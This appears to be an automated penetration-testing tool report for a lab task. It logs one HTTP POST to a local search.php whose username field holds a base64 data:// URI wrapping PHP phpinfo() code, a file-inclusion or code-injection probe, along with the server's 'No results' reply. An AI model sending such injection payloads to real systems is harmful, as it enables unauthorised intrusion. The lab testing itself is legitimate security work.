# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-5
- **Call ID**: 3JWuc3KLzRIwZx4SdXq4pz2ezIw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (329 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 80
Content-Type: application/x-www-form-urlencoded

username=data%3A%2F%2Ftext%2Fplain%3Bbase64%2CPD9waHAgcGhwaW5mbygpOyA%2FPg%3D%3D
[info] remote 127.0.0.1:8080 is open
[info] dns: 194ns, connect: 219.939µs, server: 2.510864ms, total: 3.045614ms
[info] response: HTTP/1.1 200 OK (body size: 372)
[info] request packet [size:329] saved to /home/djx/yakit-projects/temp/http-request-1910277571.txt
[info] response packet [size:570] saved to /home/djx/yakit-projects/temp/http-response-379368007.txt
[info] response packet (570 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:40:21 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>
``````````

## STDERR

(empty)
